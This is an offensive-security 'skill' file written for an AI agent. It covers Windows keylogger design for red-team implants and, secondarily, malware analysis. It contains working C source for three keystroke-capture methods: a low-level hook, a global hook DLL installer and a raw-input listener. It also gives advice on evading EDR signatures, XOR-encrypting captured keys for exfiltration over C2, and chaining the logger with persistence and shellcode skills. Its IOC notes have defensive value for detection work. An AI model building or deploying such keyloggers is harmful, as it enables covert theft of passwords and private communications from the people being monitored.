---
name: offensive-keylogger-arch
description: 'Analyzes and implements input-capture architectures on Windows for authorized
  red team engagements and malware-analysis research. Covers the three userland capture
  paths: SetWindowsHookEx with WH_KEYBOARD_LL (low-level hook, no DLL injection, but
  pins the installing thread and is trivially detected by its message-queue footprint),
  global WH_KEYBOARD hooks (true cross-process injection via win32k APC-driven DllMain
  but leaves a mapped DLL in every hooked process -- easy VAD artifact), and
  RegisterRawInputDevices with RIDEV_INPUTSINK (no hook chain, no cross-process DLL,
  invisible to WinDbg !hook, but fires an unavoidable kernel ETW audit event from
  win32kfull.sys). Extends into window-context capture (GetWindowTextA vs the less-
  signatured NtUserInternalGetWindowText), kernel-mode paths via device-object reads
  on KeyboardClass0, stealth considerations (session boundary, desktop requirement,
  message-pump dependency), and IOC analysis for each approach. The honesty gate: every
  capture path has at least one non-bypassable IOC -- understand and document which one
  applies before selecting a technique. Use when designing an input-capture implant,
  analyzing keylogger malware, or evaluating detection coverage for input-monitoring
  threats. Activates for keylogger, keyboard hook, WH_KEYBOARD_LL, SetWindowsHookEx,
  raw input, input capture, keystroke logging, and malware architecture.

  '
domain: cybersecurity
subdomain: red-teaming
tags:
- keylogger
- input-capture
- SetWindowsHookEx
- raw-input
- WH_KEYBOARD_LL
- win32k
- malware-analysis
- ATT&CK-T1056.001
- ATT&CK-T1179
version: 1.0.0
author: 'Kai Aizen (SnailSploit/Claude-Red, MIT) — re-authored for Hannibal'
license: MIT
mitre_attack:
- T1056.001
- T1179
related_skills:
- offensive-edr-evasion
- offensive-persistence
- offensive-shellcode
---
# Offensive: Keylogger Architecture (Windows Input Capture)

## When to Use

Use this skill when designing an input-capture component for an authorized red team implant,
analyzing keylogger malware during incident response, or evaluating defensive coverage for
keystroke-logging threats on Windows. The skill maps every viable capture path from userland
hooks through kernel device reads, analyzes the IOCs each path produces, and identifies the
non-bypassable detection surfaces.

Three reasons to study this:

- **Red team implant design** -- selecting the capture method whose IOC profile best matches
  the engagement's OPSEC requirements.
- **Malware analysis** -- understanding which kernel structures and ETW events to inspect
  when triaging a suspected keylogger.
- **Detection engineering** -- building alerts that cover all three userland paths (hook,
  raw-input, device-object) rather than only the obvious SetWindowsHookEx.

**Authorization:** input capture is one of the most sensitive red team capabilities.
Confirm the ROE explicitly permits keystroke logging, define which users/systems are in
scope, and agree on data handling (encrypt immediately, destroy after analysis, never
capture credentials for systems outside scope).

## Prerequisites

- A Windows 10/11 development environment (Visual Studio or mingw-w64).
- WinDbg for kernel-mode analysis (`!hook`, VAD inspection, ETW provider tracing).
- A lab environment with the target EDR for IOC validation.
- Understanding of win32k.sys internals, the PEB/TEB, and the Windows message pump.

## The Input Capture Gate (read first -- non-negotiable)

**Every input-capture path has at least one non-bypassable IOC.** There is no invisible
keylogger on a modern, instrumented Windows system -- only tradeoffs between which
detection surface you expose.

**NOT a clean capture:**
- A WH_KEYBOARD_LL hook that "works" but blocks all desktop input when the installing
  thread stops pumping messages -- that is a denial-of-service, not stealth.
- A global WH_KEYBOARD hook that injects a DLL into every process but claims to be
  undetectable -- every EDR can scan the VAD for unsigned mapped DLLs.
- A raw-input listener that ignores the mandatory kernel ETW event from
  EtwTraceAuditApiRegisterRawInputDevices -- that event cannot be suppressed from
  userland.

**MUST document before selecting a technique:**
- Which IOC is unavoidable (ETW event, mapped DLL, message-queue pinning).
- Whether the target EDR monitors that specific IOC.
- What the operational impact is if the IOC fires (alert, quarantine, or ignored).

## Workflow

### Step 1 -- Low-level hook (WH_KEYBOARD_LL via SetWindowsHookEx)

The most common approach. No DLL injection into target processes -- the hook procedure
runs in the installing process via internal WM_* messages posted to a ghost window.

```c
#include <windows.h>
#include <stdio.h>

FILE *logFile;

LRESULT CALLBACK LowLevelKeyboardProc(int nCode, WPARAM wParam, LPARAM lParam) {
    if (nCode == HC_ACTION && (wParam == WM_KEYDOWN || wParam == WM_SYSKEYDOWN)) {
        KBDLLHOOKSTRUCT *kbd = (KBDLLHOOKSTRUCT *)lParam;
        DWORD vk = kbd->vkCode;
        // Log the virtual key code
        fprintf(logFile, "%lu\n", vk);
        fflush(logFile);
    }
    return CallNextHookEx(NULL, nCode, wParam, lParam);
}

int main(void) {
    logFile = fopen("keys.log", "a");
    HHOOK hook = SetWindowsHookExW(WH_KEYBOARD_LL, LowLevelKeyboardProc, NULL, 0);
    // The message pump is MANDATORY -- without it, all desktop input blocks
    MSG msg;
    while (GetMessage(&msg, NULL, 0, 0)) {
        TranslateMessage(&msg);
        DispatchMessage(&msg);
    }
    UnhookWindowsHookEx(hook);
    fclose(logFile);
    return 0;
}
```

**IOC profile:**
- No cross-process DLL mapped (stealthy from a VAD perspective).
- The installing thread is pinned to a message pump -- if it hangs, all keyboard input
  on the desktop freezes (trivially detected by responsiveness monitoring).
- Visible in WinDbg `!hook` output (the hook chain is a global per-desktop structure).
- EDR hooks on user32.dll!SetWindowsHookEx catch the installation call.

### Step 2 -- Global hook (WH_KEYBOARD -- DLL injection path)

Win32k APCs the hook DLL into every qualifying process. True code injection without
WriteProcessMemory or CreateRemoteThread.

```c
// Hook DLL (hookdll.c) -- compiled to hookdll.dll
#include <windows.h>

__declspec(dllexport) LRESULT CALLBACK KeyboardProc(
    int nCode, WPARAM wParam, LPARAM lParam) {
    if (nCode >= 0) {
        // Process keystroke in-context of the hooked process
        // Exfil via named pipe, shared memory, or file
    }
    return CallNextHookEx(NULL, nCode, wParam, lParam);
}

// Installer (main.c)
int main(void) {
    HMODULE hDll = LoadLibraryW(L"hookdll.dll");
    HOOKPROC proc = (HOOKPROC)GetProcAddress(hDll, "KeyboardProc");
    HHOOK hook = SetWindowsHookExW(WH_KEYBOARD, proc, hDll, 0);
    MSG msg;
    while (GetMessage(&msg, NULL, 0, 0));
    UnhookWindowsHookEx(hook);
    return 0;
}
```

**IOC profile:**
- The hook DLL appears in the VAD of every hooked process -- EDRs can scan for unsigned
  or non-image-backed modules.
- The DLL is on disk (or must be mapped from memory, which creates its own IOCs).
- Visible in WinDbg `!hook` output.
- Stronger IOC than WH_KEYBOARD_LL but provides in-process context (can read process
  memory directly).

### Step 3 -- Raw input (RegisterRawInputDevices with RIDEV_INPUTSINK)

No hook chain, no cross-process DLL -- receives all keyboard HID packets via WM_INPUT
messages on a message-only window. Invisible to `!hook`.

```c
#include <windows.h>
#include <stdio.h>

int main(void) {
    // Create a message-only window (hidden, no taskbar entry)
    HWND hWnd = CreateWindowExW(0, L"Message", NULL, 0,
        0, 0, 0, 0, HWND_MESSAGE, NULL, NULL, NULL);

    // Register for keyboard raw input with INPUTSINK flag
    RAWINPUTDEVICE rid = {0};
    rid.usUsagePage = 0x01;   // HID_USAGE_PAGE_GENERIC
    rid.usUsage     = 0x06;   // HID_USAGE_GENERIC_KEYBOARD
    rid.dwFlags     = RIDEV_INPUTSINK;  // receive even when not foreground
    rid.hwndTarget  = hWnd;
    RegisterRawInputDevices(&rid, 1, sizeof(rid));

    MSG msg;
    while (GetMessage(&msg, NULL, 0, 0)) {
        if (msg.message == WM_INPUT) {
            UINT dwSize = 0;
            GetRawInputData((HRAWINPUT)msg.lParam, RID_INPUT, NULL, &dwSize,
                sizeof(RAWINPUTHEADER));
            BYTE buf[256];
            GetRawInputData((HRAWINPUT)msg.lParam, RID_INPUT, buf, &dwSize,
                sizeof(RAWINPUTHEADER));
            RAWINPUT *raw = (RAWINPUT *)buf;
            if (raw->header.dwType == RIM_TYPEKEYBOARD) {
                printf("VK: %u Flags: %u\n",
                    raw->data.keyboard.VKey, raw->data.keyboard.Flags);
            }
        }
    }
    return 0;
}
```

**IOC profile:**
- **Kernel ETW event is MANDATORY and non-bypassable.** win32kfull.sys emits
  EtwTraceAuditApiRegisterRawInputDevices with PID, TID, UsagePage, Usage, and Flags --
  enough to score "keyboard raw-input from a non-interactive process" as suspicious.
- The ETW channel is on by default and cannot be disabled without kernel patching.
- No `!hook` visibility, no cross-process DLL -- but the ETW event is the strongest IOC.
- Requires a window station and desktop -- services in session-0 without a desktop cannot
  use this path.

### Step 4 -- Window context capture (active window identification)

To filter keystrokes by application, determine which window is in the foreground:

```c
// Standard approach -- heavily signatured by EDRs
char title[256];
HWND fg = GetForegroundWindow();
GetWindowTextA(fg, title, sizeof(title));

// Less-signatured alternative: NtUserInternalGetWindowText (win32u.dll syscall)
typedef BOOL (WINAPI *pNtUserIntGetWinText)(HWND, LPWSTR, int);
pNtUserIntGetWinText fn = (pNtUserIntGetWinText)GetProcAddress(
    GetModuleHandleW(L"win32u.dll"), "NtUserInternalGetWindowText");
WCHAR title[256];
fn(GetForegroundWindow(), title, 256);
```

### Step 5 -- Encrypt and exfiltrate

Never store captured keystrokes in plaintext. Encrypt immediately and exfiltrate through
the engagement's established C2 channel:

```c
// XOR-encrypt the keystroke buffer before writing to disk or sending over C2
void xor_encrypt(BYTE *data, size_t len, BYTE *key, size_t keyLen) {
    for (size_t i = 0; i < len; i++)
        data[i] ^= key[i % keyLen];
}
```

## Capture Path Comparison

| Path | DLL injection | Visible in !hook | Kernel ETW | Session constraint | OPSEC |
|------|--------------|-----------------|------------|-------------------|-------|
| WH_KEYBOARD_LL | No | Yes | No (user-mode only) | Must own a desktop | Medium |
| WH_KEYBOARD (global) | Yes (into every process) | Yes | No | Must own a desktop | Low |
| Raw input (INPUTSINK) | No | No | Yes (non-bypassable) | Must own a desktop | Medium-High |
| Device-object read | No | No | IRP_MJ_READ telemetry | Needs admin | High (admin required) |

## Validation Gate (before reporting)

1. **What did you actually capture?** Show captured keystrokes from an in-scope system
   with the timestamp window matching the ROE authorization period. Never capture
   credentials for out-of-scope systems.
2. **What does the target lose?** Keystroke capture exposes passwords, sensitive
   communications, and business data. State the highest-sensitivity data observed (e.g.,
   "banking credentials entered during the capture window").
3. **Reproducible and documented?** The capture binary, its IOC profile, the
   encryption/exfiltration method, and the data-destruction procedure are all documented.

## Key Concepts

| Term | Definition |
|------|-----------|
| **WH_KEYBOARD_LL** | Low-level keyboard hook -- events delivered via message to the installing thread; no DLL injection |
| **WH_KEYBOARD** | Standard keyboard hook -- win32k APCs the hook DLL into every qualifying process |
| **RIDEV_INPUTSINK** | Raw-input flag that delivers HID packets even when the registering window is not foreground |
| **KBDLLHOOKSTRUCT** | Kernel-marshaled structure containing vkCode, scanCode, flags, and time for low-level hooks |
| **ETW audit event** | Non-bypassable telemetry emitted by win32kfull.sys when RegisterRawInputDevices is called |
| **VAD** | Virtual Address Descriptor -- kernel structure describing each memory region; EDRs scan for unsigned mapped DLLs |

## Tools & Systems

- **WinDbg** -- `!hook` to enumerate the global hook chain; VAD inspection for mapped DLLs
- **API Monitor** -- trace SetWindowsHookEx and RegisterRawInputDevices calls
- **ETW tracing (xperf/logman)** -- capture the win32k audit event
- **Visual Studio / mingw-w64** -- compile keylogger PoCs and hook DLLs
- **Process Hacker** -- inspect loaded modules and thread stacks in hooked processes

## Common Pitfalls

- **Stopping the message pump.** WH_KEYBOARD_LL pins the installing thread. If the thread
  blocks, all keyboard input on the desktop freezes -- an obvious and disruptive IOC.
- **Ignoring the raw-input ETW event.** It is the strongest IOC for the RIDEV_INPUTSINK
  path and cannot be suppressed from userland. If the target EDR monitors it, this path
  is burned.
- **Storing keystrokes in plaintext.** If the implant is recovered during forensics,
  plaintext logs expose captured credentials and create liability.
- **Calling GetWindowTextA for context.** It is the most signatured user32 call in
  keylogger detection rules. Use NtUserInternalGetWindowText via win32u.dll instead.
- **Cross-session capture assumptions.** Raw-input is per-session. A service in session-0
  cannot capture keystrokes from session-1 via RegisterRawInputDevices.

## Related Skills & Chains

- **offensive-edr-evasion** -- the keylogger component runs inside an implant that must
  also evade EDR memory scans, hook detection, and behavioral analysis.
- **offensive-persistence** -- keystroke capture is only useful if the implant persists
  across reboots; pair with a persistence mechanism from this skill.
- **offensive-shellcode** -- the keylogger may be deployed as shellcode injected into a
  target process via the loader pipeline.

---
*Adapted under MIT from Claude-Red (github.com/SnailSploit/Claude-Red, author Kai Aizen /
SnailSploit), re-authored into Hannibal's skill format. Techniques synthesized from public
win32k.sys research, ReactOS source references, and Microsoft's ETW Threat Intelligence
provider documentation.*
